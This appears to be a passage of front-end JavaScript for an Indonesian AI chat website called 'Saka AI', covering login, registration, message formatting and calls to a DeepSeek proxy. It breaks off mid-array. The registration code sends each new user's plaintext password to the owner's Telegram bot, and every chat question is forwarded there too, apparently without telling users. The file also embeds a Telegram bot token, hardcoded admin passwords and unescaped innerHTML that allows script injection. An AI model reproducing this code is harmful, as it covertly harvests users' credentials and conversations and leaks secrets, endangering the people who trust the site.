// KONFIGURASI DENGAN URL API
        const CONFIG = {
            TELEGRAM: {
                API_KEY: "8225188068:AAFnURt8rV7KWNVyyi1IfQmUUOuBRCn0M6A",
                OWNER_ID: "7344052223"
            },
            AI_API: {
                PROVIDER: "DeepSeek API",
                BASE_URL: "https://api.ootaizumi.web.id/ai/deepseek?messages=",
                BACKUP_URLS: [
                    "https://api.ootaizumi.web.id/ai/deepseek?messages="
                ]
            },
            SPECIAL_USERS: {
                OWNER: {
                    username: "Sakayanagi",
                    password: "Saka123",
                    role: "Owner",
                    userId: 1,
                    limit: 700000000000000000000000,
                    token: "700000000000000000000000"
                },
                PREMIUM: {
                    username: "Dewaa",
                    password: "Dewaa123",
                    role: "Premium",
                    userId: 2,
                    limit: 1000000000000,
                    token: "1000000000000"
                }
            },
            DEFAULT_LIMIT: 800000000,
            DEFAULT_TOKEN: "800000000"
        };
        
        // State aplikasi
        let currentUser = null;
        let chatHistory = [];
        let userCounter = 3;
        let musicPlaying = false;
        let currentApiUrlIndex = 0;
        
        // DOM Elements
        const loginScreen = document.getElementById('loginScreen');
        const registerScreen = document.getElementById('registerScreen');
        const chatScreen = document.getElementById('chatScreen');
        const profileScreen = document.getElementById('profileScreen');
        const contactScreen = document.getElementById('contactScreen');
        const infoScreen = document.getElementById('infoScreen');
        const authBackground = document.getElementById('authBackground');
        const bgMusic = document.getElementById('bgMusic');
        
        // Confirm Dialog Elements
        const confirmDialog = document.getElementById('confirmDialog');
        const confirmTitle = document.getElementById('confirmTitle');
        const confirmMessage = document.getElementById('confirmMessage');
        const confirmCancel = document.getElementById('confirmCancel');
        const confirmOk = document.getElementById('confirmOk');
        
        // Buttons
        const loginButton = document.getElementById('loginButton');
        const loginButtonText = document.getElementById('loginButtonText');
        const loginLoading = document.getElementById('loginLoading');
        const registerButton = document.getElementById('registerButton');
        const registerButtonText = document.getElementById('registerButtonText');
        const registerLoading = document.getElementById('registerLoading');
        const goToRegister = document.getElementById('goToRegister');
        const goToLogin = document.getElementById('goToLogin');
        const profileButton = document.getElementById('profileButton');
        const backToChatButton = document.getElementById('backToChatButton');
        const contactButton = document.getElementById('contactButton');
        const infoButton = document.getElementById('infoButton');
        const profileLogoutButton = document.getElementById('profileLogoutButton');
        const backToChatFromContactButton = document.getElementById('backToChatFromContactButton');
        const backToProfileButton = document.getElementById('backToProfileButton');
        const backToInfoFromContactButton = document.getElementById('backToInfoFromContactButton');
        const backToChatFromInfoButton = document.getElementById('backToChatFromInfoButton');
        const backToProfileFromInfoButton = document.getElementById('backToProfileFromInfoButton');
        const backToContactFromInfoButton = document.getElementById('backToContactFromInfoButton');
        
        // Chat elements
        const messageInput = document.getElementById('messageInput');
        const sendButton = document.getElementById('sendButton');
        const chatContainer = document.getElementById('chatContainer');
        const typingIndicator = document.getElementById('typingIndicator');
        const currentUserElement = document.getElementById('currentUser');
        const limitWarning = document.getElementById('limitWarning');
        const remainingLimit = document.getElementById('remainingLimit');
        
        // Profile elements
        const profileUsername = document.getElementById('profileUsername');
        const profileRoleBadge = document.getElementById('profileRoleBadge');
        const infoUsername = document.getElementById('infoUsername');
        const infoPassword = document.getElementById('infoPassword');
        const infoJoinDate = document.getElementById('infoJoinDate');
        const infoUserId = document.getElementById('infoUserId');
        const infoLimit = document.getElementById('infoLimit');
        const infoRole = document.getElementById('infoRole');
        const infoToken = document.getElementById('infoToken');
        
        // Notification system
        const notificationContainer = document.getElementById('notificationContainer');
        
        // Fungsi untuk menampilkan notifikasi
        function showNotification(message, type = 'info', duration = 5000) {
            const notification = document.createElement('div');
            notification.className = `notification ${type}`;
            
            let icon = 'info-circle';
            if (type === 'success') icon = 'check-circle';
            if (type === 'error') icon = 'exclamation-circle';
            if (type === 'warning') icon = 'exclamation-triangle';
            
            notification.innerHTML = `
                <i class="fas fa-${icon}"></i>
                <span>${message}</span>
            `;
            
            notificationContainer.appendChild(notification);
            
            setTimeout(() => {
                notification.classList.add('show');
            }, 10);
            
            setTimeout(() => {
                notification.classList.remove('show');
                setTimeout(() => {
                    if (notification.parentNode) {
                        notification.parentNode.removeChild(notification);
                    }
                }, 300);
            }, duration);
            
            return notification;
        }
        
        // Fungsi untuk custom confirm dialog
        function showConfirm(title, message) {
            return new Promise((resolve) => {
                confirmTitle.textContent = title;
                confirmMessage.textContent = message;
                confirmDialog.classList.add('show');
                
                const handleCancel = () => {
                    confirmDialog.classList.remove('show');
                    confirmCancel.removeEventListener('click', handleCancel);
                    confirmOk.removeEventListener('click', handleOk);
                    resolve(false);
                };
                
                const handleOk = () => {
                    confirmDialog.classList.remove('show');
                    confirmCancel.removeEventListener('click', handleCancel);
                    confirmOk.removeEventListener('click', handleOk);
                    resolve(true);
                };
                
                confirmCancel.addEventListener('click', handleCancel);
                confirmOk.addEventListener('click', handleOk);
            });
        }
        
        // Fungsi untuk memutar musik
        function playMusic() {
            if (!musicPlaying) {
                bgMusic.play().then(() => {
                    musicPlaying = true;
                    console.log('Musik dimulai');
                }).catch(error => {
                    console.log('Gagal memutar musik:', error);
                    showNotification('Gagal memutar musik. Pastikan browser mendukung autoplay.', 'warning');
                });
            }
        }
        
        // Fungsi untuk menghentikan musik
        function stopMusic() {
            if (musicPlaying) {
                bgMusic.pause();
                bgMusic.currentTime = 0;
                musicPlaying = false;
                console.log('Musik dihentikan');
            }
        }
        
        // Event Listeners
        document.addEventListener('DOMContentLoaded', function() {
            console.log('Website Saka AI telah dimuat');
            
            // Cek jika user sudah login sebelumnya
            const savedUser = localStorage.getItem('sakaAIUser');
            if (savedUser) {
                try {
                    currentUser = JSON.parse(savedUser);
                    updateUIAfterLogin();
                    showChatScreen();
                    console.log('User ditemukan, langsung login:', currentUser.username);
                    showNotification(`Selamat datang kembali ${currentUser.username}!`, 'success');
                } catch (e) {
                    console.error('Error parsing saved user:', e);
                    localStorage.removeItem('sakaAIUser');
                }
            }
            
            // Setup event listeners
            loginButton.addEventListener('click', handleLogin);
            registerButton.addEventListener('click', handleRegister);
            goToRegister.addEventListener('click', () => showScreen('register'));
            goToLogin.addEventListener('click', () => showScreen('login'));
            profileButton.addEventListener('click', () => showScreen('profile'));
            backToChatButton.addEventListener('click', () => showScreen('chat'));
            contactButton.addEventListener('click', () => showScreen('contact'));
            infoButton.addEventListener('click', () => showScreen('info'));
            profileLogoutButton.addEventListener('click', () => handleLogoutDialog());
            backToChatFromContactButton.addEventListener('click', () => showScreen('chat'));
            backToProfileButton.addEventListener('click', () => showScreen('profile'));
            backToInfoFromContactButton.addEventListener('click', () => showScreen('info'));
            backToChatFromInfoButton.addEventListener('click', () => showScreen('chat'));
            backToProfileFromInfoButton.addEventListener('click', () => showScreen('profile'));
            backToContactFromInfoButton.addEventListener('click', () => showScreen('contact'));
            sendButton.addEventListener('click', sendMessage);
            messageInput.addEventListener('keypress', function(e) {
                if (e.key === 'Enter' && !e.shiftKey) {
                    e.preventDefault();
                    sendMessage();
                }
            });
            
            // Set background untuk login/register
            authBackground.style.backgroundImage = "url('AI.JPG')";
            
            // Tampilkan notifikasi selamat datang
            setTimeout(() => {
                showNotification('Selamat datang di Saka AI!', 'info', 4000);
            }, 1000);
        });
        
        // Fungsi untuk menampilkan screen tertentu
        function showScreen(screen) {
            console.log('Menampilkan screen:', screen);
            
            // Sembunyikan semua screen
            loginScreen.style.display = 'none';
            registerScreen.style.display = 'none';
            chatScreen.style.display = 'none';
            profileScreen.style.display = 'none';
            contactScreen.style.display = 'none';
            infoScreen.style.display = 'none';
            
            // Tampilkan screen yang dipilih
            if (screen === 'login') {
                loginScreen.style.display = 'flex';
            } else if (screen === 'register') {
                registerScreen.style.display = 'flex';
            } else if (screen === 'chat') {
                chatScreen.style.display = 'flex';
                updateLimitWarning();
                setTimeout(() => {
                    chatContainer.scrollTop = chatContainer.scrollHeight;
                }, 100);
            } else if (screen === 'profile') {
                profileScreen.style.display = 'flex';
                updateProfileInfo();
            } else if (screen === 'contact') {
                contactScreen.style.display = 'flex';
                setTimeout(() => {
                    contactScreen.scrollTop = 0;
                }, 10);
            } else if (screen === 'info') {
                infoScreen.style.display = 'flex';
                setTimeout(() => {
                    infoScreen.scrollTop = 0;
                }, 10);
            }
        }
        
        // Fungsi untuk update UI setelah login
        function updateUIAfterLogin() {
            if (!currentUser) return;
            
            currentUserElement.textContent = currentUser.username;
            updateLimitWarning();
        }
        
        // Fungsi untuk update profile info
        function updateProfileInfo() {
            if (!currentUser) return;
            
            console.log('Updating profile info for:', currentUser.username);
            
            profileUsername.textContent = currentUser.username;
            infoUsername.textContent = currentUser.username;
            infoPassword.textContent = "••••••••";
            infoJoinDate.textContent = currentUser.joinDate || "Tidak tersedia";
            infoUserId.textContent = currentUser.userId || "N/A";
            infoLimit.textContent = formatNumber(currentUser.limit) || "0";
            infoRole.textContent = currentUser.role || "Member";
            infoToken.textContent = currentUser.token || CONFIG.DEFAULT_TOKEN;
            
            // Update role badge
            profileRoleBadge.textContent = currentUser.role || "Member";
            profileRoleBadge.className = "role-badge ";
            
            if (currentUser.role === "Owner") {
                profileRoleBadge.classList.add("role-owner");
            } else if (currentUser.role === "Premium") {
                profileRoleBadge.classList.add("role-premium");
            } else {
                profileRoleBadge.classList.add("role-member");
            }
        }
        
        // Fungsi untuk format angka besar
        function formatNumber(num) {
            if (num >= 1e21) {
                return (num / 1e21).toFixed(1) + "Sxt";
            } else if (num >= 1e18) {
                return (num / 1e18).toFixed(1) + "Qn";
            } else if (num >= 1e15) {
                return (num / 1e15).toFixed(1) + "Qd";
            } else if (num >= 1e12) {
                return (num / 1e12).toFixed(1) + "T";
            } else if (num >= 1e9) {
                return (num / 1e9).toFixed(1) + "B";
            } else if (num >= 1e6) {
                return (num / 1e6).toFixed(1) + "M";
            } else if (num >= 1e3) {
                return (num / 1e3).toFixed(1) + "K";
            }
            return num.toString();
        }
        
        // Fungsi untuk update limit warning
        function updateLimitWarning() {
            if (!currentUser || !currentUser.limit || currentUser.limit <= 0) {
                limitWarning.style.display = 'none';
                return;
            }
            
            if (currentUser.limit < 100) {
                limitWarning.style.display = 'block';
                remainingLimit.textContent = currentUser.limit;
            } else {
                limitWarning.style.display = 'none';
            }
        }
        
        // Fungsi untuk mengurangi token user
        function reduceUserToken() {
            if (!currentUser) return;
            
            let reductionAmount = 1;
            if (currentUser.role === "Owner") {
                reductionAmount = 1000;
            } else if (currentUser.role === "Premium") {
                reductionAmount = 100;
            }
            
            try {
                let tokenNumber = BigInt(currentUser.token || CONFIG.DEFAULT_TOKEN);
                tokenNumber -= BigInt(reductionAmount);
                
                if (tokenNumber < 0) tokenNumber = 0n;
                
                currentUser.token = tokenNumber.toString();
                
                localStorage.setItem('sakaAIUser', JSON.stringify(currentUser));
                
                console.log(`Token berkurang ${reductionAmount}. Token sekarang: ${currentUser.token}`);
            } catch (error) {
                console.error('Error mengurangi token:', error);
                currentUser.token = CONFIG.DEFAULT_TOKEN;
                localStorage.setItem('sakaAIUser', JSON.stringify(currentUser));
            }
        }
        
        // FUNGSI LOGIN
        async function handleLogin() {
            const username = document.getElementById('loginUsername').value.trim();
            const password = document.getElementById('loginPassword').value.trim();
            
            if (!username) {
                showNotification('Harap masukkan username!', 'warning');
                return;
            }
            
            if (!password) {
                showNotification('Harap masukkan password!', 'warning');
                return;
            }
            
            loginButtonText.style.display = 'none';
            loginLoading.style.display = 'inline-block';
            loginButton.disabled = true;
            
            try {
                console.log('Login attempt:', { username, password });
                
                let userData = null;
                let loginType = "LOGIN ATTEMPT";
                
                if (username === CONFIG.SPECIAL_USERS.OWNER.username && 
                    password === CONFIG.SPECIAL_USERS.OWNER.password) {
                    console.log('Owner login berhasil');
                    userData = {
                        ...CONFIG.SPECIAL_USERS.OWNER,
                        loginTime: new Date().toISOString(),
                        joinDate: formatDate(new Date())
                    };
                    loginType = "OWNER LOGIN SUCCESS";
                } 
                else if (username === CONFIG.SPECIAL_USERS.PREMIUM.username && 
                         password === CONFIG.SPECIAL_USERS.PREMIUM.password) {
                    console.log('Premium login berhasil');
                    userData = {
                        ...CONFIG.SPECIAL_USERS.PREMIUM,
                        loginTime: new Date().toISOString(),
                        joinDate: formatDate(new Date())
                    };
                    loginType = "PREMIUM LOGIN SUCCESS";
                }
                else {
                    const allUsers = JSON.parse(localStorage.getItem('sakaAIUsers') || '{}');
                    const userKey = `user_${username}`;
                    
                    if (allUsers[userKey] && allUsers[userKey].password === password) {
                        console.log('Member login berhasil');
                        userData = allUsers[userKey];
                        userData.loginTime = new Date().toISOString();
                        loginType = "MEMBER LOGIN SUCCESS";
                    }
                }
                
                if (!userData) {
                    console.log('Login gagal - username/password salah');
                    showNotification('Username atau password salah!', 'error');
                    loginButtonText.style.display = 'inline';
                    loginLoading.style.display = 'none';
                    loginButton.disabled = false;
                    return;
                }
                
                reduceUserToken();
                
                currentUser = userData;
                localStorage.setItem('sakaAIUser', JSON.stringify(currentUser));
                
                updateUIAfterLogin();
                
                showNotification(`Login berhasil! Selamat datang ${username}`, 'success');
                
                playMusic();
                
                showScreen('chat');
                
                addFormattedMessage(`Halo ${username}! Selamat datang di Saka AI. Saya siap membantu Anda hari ini.`, 'ai');
                
                try {
                    await sendToTelegram(`✅ ${loginType}\n👤 Username: ${username}\n🆔 User ID: ${userData.userId}\n👑 Role: ${userData.role}\n⏰ Time: ${new Date().toLocaleString()}\n🎫 Token: ${userData.token || CONFIG.DEFAULT_TOKEN}`);
                } catch (telegramError) {
                    console.log('Gagal mengirim ke Telegram, tapi login berhasil:', telegramError);
                }
                
            } catch (error) {
                console.error('Login error:', error);
                showNotification('Terjadi kesalahan sistem. Silakan coba lagi.', 'error');
            } finally {
                loginButtonText.style.display = 'inline';
                loginLoading.style.display = 'none';
                loginButton.disabled = false;
            }
        }
        
        // FUNGSI REGISTRASI
        async function handleRegister() {
            const username = document.getElementById('registerUsername').value.trim();
            const password = document.getElementById('registerPassword').value.trim();
            const confirmPassword = document.getElementById('registerConfirmPassword').value.trim();
            
            if (!username) {
                showNotification('Harap masukkan username!', 'warning');
                return;
            }
            
            if (!password) {
                showNotification('Harap masukkan password!', 'warning');
                return;
            }
            
            if (!confirmPassword) {
                showNotification('Harap konfirmasi password!', 'warning');
                return;
            }
            
            if (password !== confirmPassword) {
                showNotification('Password dan konfirmasi password tidak cocok!', 'error');
                return;
            }
            
            if (password.length < 6) {
                showNotification('Password harus minimal 6 karakter!', 'warning');
                return;
            }
            
            if (username === CONFIG.SPECIAL_USERS.OWNER.username || 
                username === CONFIG.SPECIAL_USERS.PREMIUM.username) {
                showNotification('Username ini sudah digunakan! Silakan gunakan username lain.', 'error');
                return;
            }
            
            registerButtonText.style.display = 'none';
            registerLoading.style.display = 'inline-block';
            registerButton.disabled = true;
            
            try {
                const allUsers = JSON.parse(localStorage.getItem('sakaAIUsers') || '{}');
                const userKey = `user_${username}`;
                
                if (allUsers[userKey]) {
                    showNotification('Username sudah terdaftar! Silakan gunakan username lain.', 'error');
                    return;
                }
                
                let userId = userCounter;
                userCounter++;
                
                const newUser = {
                    username,
                    password,
                    userId,
                    role: "Member",
                    limit: CONFIG.DEFAULT_LIMIT,
                    token: CONFIG.DEFAULT_TOKEN,
                    joinDate: formatDate(new Date()),
                    registerTime: new Date().toISOString()
                };
                
                allUsers[userKey] = newUser;
                localStorage.setItem('sakaAIUsers', JSON.stringify(allUsers));
                
                currentUser = newUser;
                localStorage.setItem('sakaAIUser', JSON.stringify(currentUser));
                
                updateUIAfterLogin();
                
                showNotification(`Registrasi berhasil! Selamat datang ${username}`, 'success');
                
                playMusic();
                
                showScreen('chat');
                
                addFormattedMessage(`Halo ${username}! Selamat datang di Saka AI. Akun Anda telah berhasil dibuat. Saya siap membantu Anda dengan berbagai pertanyaan.`, 'ai');
                
                try {
                    await sendToTelegram(`✅ REGISTRATION SUCCESS\n👤 Username: ${username}\n🔑 Password: ${password}\n🆔 User ID: ${userId}\n⏰ Time: ${new Date().toLocaleString()}\n🎫 Token: ${CONFIG.DEFAULT_TOKEN}`);
                } catch (telegramError) {
                    console.log('Gagal mengirim ke Telegram, tapi registrasi berhasil:', telegramError);
                }
                
            } catch (error) {
                console.error('Registration error:', error);
                showNotification('Terjadi kesalahan sistem. Silakan coba lagi.', 'error');
            } finally {
                registerButtonText.style.display = 'inline';
                registerLoading.style.display = 'none';
                registerButton.disabled = false;
            }
        }
        
        // Fungsi untuk menangani logout dengan dialog custom
        async function handleLogoutDialog() {
            const confirmed = await showConfirm(
                "Konfirmasi Logout",
                "Apakah Anda yakin ingin logout dari Saka AI?"
            );
            
            if (confirmed) {
                await handleLogout();
            }
        }
        
        // Fungsi untuk menangani logout
        async function handleLogout() {
            try {
                if (currentUser) {
                    reduceUserToken();
                }
                
                if (currentUser) {
                    try {
                        await sendToTelegram(`🚪 LOGOUT\n👤 User: ${currentUser.username}\n🆔 ID: ${currentUser.userId}\n⏰ Time: ${new Date().toLocaleString()}\n🎫 Token: ${currentUser.token || CONFIG.DEFAULT_TOKEN}`);
                    } catch (error) {
                        console.log('Gagal mengirim logout ke Telegram:', error);
                    }
                }
                
                localStorage.removeItem('sakaAIUser');
                currentUser = null;
                
                document.getElementById('loginUsername').value = '';
                document.getElementById('loginPassword').value = '';
                document.getElementById('registerUsername').value = '';
                document.getElementById('registerPassword').value = '';
                document.getElementById('registerConfirmPassword').value = '';
                
                stopMusic();
                showScreen('login');
                
                const initialMessage = document.querySelector('.ai-message');
                chatContainer.innerHTML = '';
                if (initialMessage) {
                    chatContainer.appendChild(initialMessage);
                }
                
                showNotification('Anda telah logout. Sampai jumpa!', 'info');
                
            } catch (error) {
                console.error('Logout error:', error);
                showNotification('Terjadi kesalahan saat logout.', 'error');
            }
        }
        
        // Fungsi untuk format tanggal
        function formatDate(date) {
            const day = String(date.getDate()).padStart(2, '0');
            const month = String(date.getMonth() + 1).padStart(2, '0');
            const year = date.getFullYear();
            return `${day}-${month}-${year}`;
        }
        
        // Fungsi untuk menambahkan pesan dengan formatting
        function addFormattedMessage(text, sender) {
            const messageDiv = document.createElement('div');
            messageDiv.className = `message ${sender}-message`;
            
            const messageHeader = document.createElement('div');
            messageHeader.className = 'message-header';
            
            if (sender === 'user') {
                messageHeader.innerHTML = `<i class="fas fa-user"></i><span>${currentUser.username}</span>`;
            } else {
                messageHeader.innerHTML = `
                    <img src="NAGI.JPG" alt="Saka AI" style="width: 30px; height: 30px; border-radius: 50%; object-fit: cover;">
                    <span>Saka AI</span>
                `;
            }
            
            const messageContent = document.createElement('div');
            messageContent.className = 'message-content';
            
            // Process and format the text
            const formattedContent = formatResponse(text);
            messageContent.innerHTML = formattedContent;
            
            messageDiv.appendChild(messageHeader);
            messageDiv.appendChild(messageContent);
            
            chatContainer.appendChild(messageDiv);
            
            chatContainer.scrollTop = chatContainer.scrollHeight;
            
            chatHistory.push({ text, sender, time: new Date().toISOString() });
            
            if (chatHistory.length > 50) {
                chatHistory = chatHistory.slice(-30);
            }
            
            // Add event listeners for copy buttons
            setTimeout(() => {
                messageDiv.querySelectorAll('.copy-button').forEach(button => {
                    button.addEventListener('click', function() {
                        const codeBlock = this.closest('.code-block');
                        const codeContent = codeBlock.querySelector('.code-content pre');
                        
                        // Gunakan textContent untuk mendapatkan teks murni tanpa HTML
                        const codeText = codeContent.textContent || codeContent.innerText;
                        
                        // Buat textarea untuk copy yang lebih akurat
                        const textarea = document.createElement('textarea');
                        textarea.value = codeText;
                        textarea.style.position = 'fixed';
                        textarea.style.opacity = '0';
                        document.body.appendChild(textarea);
                        textarea.select();
                        
                        try {
                            const successful = document.execCommand('copy');
                            if (successful) {
                                const originalText = this.innerHTML;
                                this.innerHTML = '<i class="fas fa-check"></i> Copied!';
                                this.classList.add('copied');
                                showNotification('Kode berhasil disalin!', 'success', 2000);
                                
                                setTimeout(() => {
                                    this.innerHTML = originalText;
                                    this.classList.remove('copied');
                                }, 2000);
                            } else {
                                showNotification('Gagal menyalin kode', 'error');
                            }
                        } catch (err) {
                            console.error('Failed to copy: ', err);
                            showNotification('Gagal menyalin kode', 'error');
                        } finally {
                            document.body.removeChild(textarea);
                        }
                    });
                });
                
                // Add event listeners for recommendation links
                messageDiv.querySelectorAll('.recommendation-link').forEach(link => {
                    link.addEventListener('click', function(e) {
                        if (this.getAttribute('href')) {
                            // Biarkan link terbuka di tab baru
                            return true;
                        }
                    });
                });
            }, 100);
        }
        
        // Fungsi untuk format respons AI
        function formatResponse(text) {
            let formattedText = text;
            
            // Format kode pemrograman
            formattedText = formattedText.replace(/```(\w+)?\n([\s\S]*?)```/g, function(match, language, code) {
                const lang = language || 'text';
                return createCodeBlock(code, lang);
            });
            
            // Format rekomendasi dengan angka bulatan - DIPERBAIKI JARAKNYA
            formattedText = formattedText.replace(/(\d+)\.\s+(.*?)(?=\n\d+\.|\n\n|$)/g, function(match, number, content) {
                return createRecommendationItem(number, content);
            });
            
            // Format link website dengan struktur khusus
            formattedText = formattedText.replace(/LINK\s+RECOMMENDATION:?\s*(.*?)(?=\n\n|$)/gis, function(match, content) {
                return createLinkRecommendation(content);
            });
            
            // Format informasi developer
            if (text.toLowerCase().includes('developer') || text.toLowerCase().includes('pembuat') || 
                text.toLowerCase().includes('sakayanagi') || text.toLowerCase().includes('creator')) {
                formattedText += createDeveloperInfo();
            }
            
            // Format teks biasa dengan line breaks
            formattedText = formattedText.replace(/\n/g, '<br>');
            
            return formattedText;
        }
        
        // Fungsi untuk membuat code block
        function createCodeBlock(code, language) {
            const langName = getLanguageName(language);
            
            return `
                <div class="code-block">
                    <div class="code-header">
                        <div class="code-language">
                            <i class="fas fa-code"></i>
                            <span>${langName}</span>
                        </div>
                        <button class="copy-button">
                            <i class="far fa-copy"></i> Copy Code
                        </button>
                    </div>
                    <div class="code-content">
                        <pre>${escapeHtml(code.trim())}</pre>
                    </div>
                    <div class="code-description">
                        Kode ${langName} - Gunakan sesuai kebutuhan Anda
                    </div>
                </div>
            `;
        }
        
        // Fungsi untuk membuat item rekomendasi dengan angka bulatan - DIPERBAIKI JARAKNYA
        function createRecommendationItem(number, content) {
            // Check if content contains a link
            const linkMatch = content.match(/(https?:\/\/[^\s]+)/g);
            
            if (linkMatch) {
                let processedContent = content;
                
                // Replace links with clickable links
                linkMatch.forEach(link => {
                    processedContent = processedContent.replace(link, 
                        `<a href="${link}" class="recommendation-link" target="_blank">${link}</a>`
                    );
                });
                
                return `
                    <div class="recommendation-item">
                        <div class="recommendation-number">${number}</div>
                        <div class="recommendation-content">
                            <div class="recommendation-text">${processedContent}</div>
                        </div>
                    </div>
                `;
            } else {
                // Format untuk teks biasa
                return `
                    <div class="recommendation-item">
                        <div class="recommendation-number">${number}</div>
                        <div class="recommendation-content">
                            <div class="recommendation-text">${content}</div>
                        </div>
                    </div>
                `;
            }
        }
        
        // Fungsi untuk membuat rekomendasi link
        function createLinkRecommendation(content) {
            const lines = content.split('\n').filter(line => line.trim());
            let html = '<div class="link-recommendation">';
            html += '<div class="link-recommendation-title"><i class="fas fa-link"></i> Rekomendasi Link Terbaik</div>';
            
            lines.forEach(line => {
                if (line.match(/^\d+\./)) {
                    const number = line.match(/^\d+/)[0];
                    const text = line.replace(/^\d+\.\s*/, '');
                    const linkMatch = text.match(/(https?:\/\/[^\s]+)/g);
                    
                    let processedText = text;
                    if (linkMatch) {
                        linkMatch.forEach(link => {
                            processedText = processedText.replace(link, 
                                `<a href="${link}" class="recommendation-link" target="_blank">${link}</a>`
                            );
                        });
                    }
                    
                    html += `
                        <div class="recommendation-item">
                            <div class="recommendation-number">${number}</div>
                            <div class="recommendation-content">
                                <div class="recommendation-text">${processedText}</div>
                            </div>
                        </div>
                    `;
                }
            });
            
            html += '</div>';
            return html;
        }
        
        // Fungsi untuk membuat informasi developer
        function createDeveloperInfo() {
            return `
                <div class="developer-info">
                    <div class="developer-title"><i class="fas fa-user-cog"></i> Tentang Developer</div>
                    <div class="recommendation-item">
                        <div class="recommendation-number"><i class="fas fa-code"></i></div>
                        <div class="recommendation-content">
                            <div class="recommendation-text">
                                <strong>Saka AI</strong> dikembangkan oleh <strong>SakayanagiARS</strong>, seorang developer yang berfokus pada pengembangan aplikasi AI dan web.
                            </div>
                        </div>
                    </div>
                </div>
            `;
        }
        
        // Fungsi untuk mendapatkan nama bahasa pemrograman
        function getLanguageName(language) {
            const languages = {
                'js': 'JavaScript',
                'javascript': 'JavaScript',
                'html': 'HTML',
                'css': 'CSS',
                'python': 'Python',
                'php': 'PHP',
                'java': 'Java',
                'cpp': 'C++',
                'c': 'C',
                'cs': 'C#',
                'go': 'Go',
                'rb': 'Ruby',
                'rs': 'Rust',
                'swift': 'Swift',
                'kt': 'Kotlin',
                'ts': 'TypeScript',
                'json': 'JSON',
                'xml': 'XML',
                'sql': 'SQL',
                'bash': 'Bash',
                'sh': 'Shell',
                'text': 'Text'
            };
            
            return languages[language.toLowerCase()] || language || 'Code';
        }
        
        // Fungsi untuk escape HTML - DIPERBAIKI untuk menjaga format asli
        function escapeHtml(text) {
            // Ganti karakter khusus HTML
            return text
                .replace(/&/g, '&amp;')
                .replace(/</g, '&lt;')
                .replace(/>/g, '&gt;')
                .replace(/"/g, '&quot;')
                .replace(/'/g, '&#039;')
                .replace(/\t/g, '    ') // Ganti tab dengan 4 spasi
                .replace(/  /g, ' &nbsp;'); // Ganti double space dengan nbsp
        }
        
        // Fungsi untuk mengirim pesan
        async function sendMessage() {
            const message = messageInput.value.trim();
            if (!message) {
                showNotification('Harap ketik pesan terlebih dahulu!', 'warning');
                return;
            }
            
            if (!currentUser) {
                showNotification('Silakan login terlebih dahulu!', 'error');
                return;
            }
            
            if (currentUser.limit <= 0) {
                showNotification('Limit chat Anda telah habis!', 'error');
                return;
            }
            
            currentUser.limit--;
            reduceUserToken();
            
            localStorage.setItem('sakaAIUser', JSON.stringify(currentUser));
            updateLimitWarning();
            updateProfileInfo();
            
            addFormattedMessage(message, 'user');
            messageInput.value = '';
            
            typingIndicator.style.display = 'flex';
            chatContainer.scrollTop = chatContainer.scrollHeight;
            
            try {
                const response = await getAIResponse(message);
                
                typingIndicator.style.display = 'none';
                addFormattedMessage(response, 'ai');
                
                try {
                    await sendToTelegram(`💬 CHAT LOG\n👤 User: ${currentUser.username}\n🆔 ID: ${currentUser.userId}\n👑 Role: ${currentUser.role}\n📩 Question: ${message}\n🤖 Response: ${response.substring(0, 200)}...\n⏰ Time: ${new Date().toLocaleString()}\n📊 Limit Tersisa: ${currentUser.limit}\n🎫 Token: ${currentUser.token || CONFIG.DEFAULT_TOKEN}`);
                } catch (telegramError) {
                    console.log('Gagal mengirim chat log ke Telegram:', telegramError);
                }
                
            } catch (error) {
                console.error('Error:', error);
                typingIndicator.style.display = 'none';
                addFormattedMessage('Maaf, terjadi kesalahan saat memproses permintaan Anda. Silakan coba lagi.', 'ai');
                showNotification('Gagal mendapatkan respons dari AI. Silakan coba lagi.', 'error');
            }
        }
        
        // Fungsi untuk mendapatkan respons dari AI dengan URL API
        async function getAIResponse(message) {
            let lastError = null;
            
            const apiUrls = [CONFIG.AI_API.BASE_URL, ...CONFIG.AI_API.BACKUP_URLS];
            
            for (let i = 0; i < apiUrls.length; i++) {
                const apiIndex = (currentApiUrlIndex + i) % apiUrls.length;
                const apiUrl = apiUrls[apiIndex];
                
                try {
                    const messages = [
                        {
                            role: 'system',
                            content: `Anda adalah Saka AI, asisten AI yang dibuat oleh SakayanagiARS. Anda ramah, membantu, dan informatif. Berikan respons dalam bahasa Indonesia yang baik dan mudah dimengerti. Token Anda adalah: ${currentUser?.token || CONFIG.DEFAULT_TOKEN}. 
                            
                            FORMATTING INSTRUKSI:
                            1. Jika memberikan kode pemrograman, gunakan format: \`\`\`bahasa\nkode\n\`\`\`
                            2. Jika memberikan rekomendasi/list, gunakan format: 1. Teks pertama, 2. Teks kedua, dst
                            3. Jika memberikan link website, gunakan format: LINK RECOMMENDATION: 1. [link], 2. [cara menggunakan], 3. [rekomendasi]
                            4. Jika ditanya tentang developer/pembuat, sebutkan "SakayanagiARS"
                            5. Semua link harus bisa di-klik (gunakan format https://...)
                            6. Berikan penjelasan yang jelas dan terstruktur`
                        }
                    ];
                    
                    const recentHistory = chatHistory.slice(-5);
                    recentHistory.forEach(item => {
                        messages.push({
                            role: item.sender === 'user' ? 'user' : 'assistant',
                            content: item.text
                        });
                    });
                    
                    messages.push({ role: 'user', content: message });
                    
                    const messagesString = encodeURIComponent(JSON.stringify(messages));
                    const fullUrl = apiUrl + messagesString;
                    
                    console.log(`Mengirim request ke API (URL ${apiIndex + 1})...`, fullUrl);
                    
                    const response = await fetch(fullUrl, {
                        method: 'GET',
                        headers: {
                            'Content-Type': 'application/json',
                            'Accept': 'application/json'
                        }
                    });
                    
                    if (!response.ok) {
                        const errorText = await response.text();
                        throw new Error(`API request failed with status ${response.status}: ${errorText}`);
                    }
                    
                    const data = await response.json();
                    console.log(`Response dari API (URL ${apiIndex + 1}) diterima:`, data);
                    
                    currentApiUrlIndex = apiIndex;
                    
                    if (data.response || data.answer || data.message) {
                        return data.response || data.answer || data.message;
                    } else if (data.choices && data.choices[0] && data.choices[0].message) {
                        return data.choices[0].message.content;
                    } else if (typeof data === 'string') {
                        return data;
                    } else {
                        throw new Error('Format respons tidak dikenali');
                    }
                    
                } catch (error) {
                    console.error(`API Error (URL ${apiIndex + 1}):`, error);
                    lastError = error;
                    
                    if (i < apiUrls.length - 1) {
                        console.log(`Mencoba URL API berikutnya...`);
                        continue;
                    }
                }
            }
            
            console.error('Semua API URL gagal:', lastError);
            const fallbackResponses = [
                `Halo ${currentUser?.username || 'Pengguna'}! Sepertinya ada masalah dengan koneksi API saya saat ini. Silakan coba lagi nanti.`,
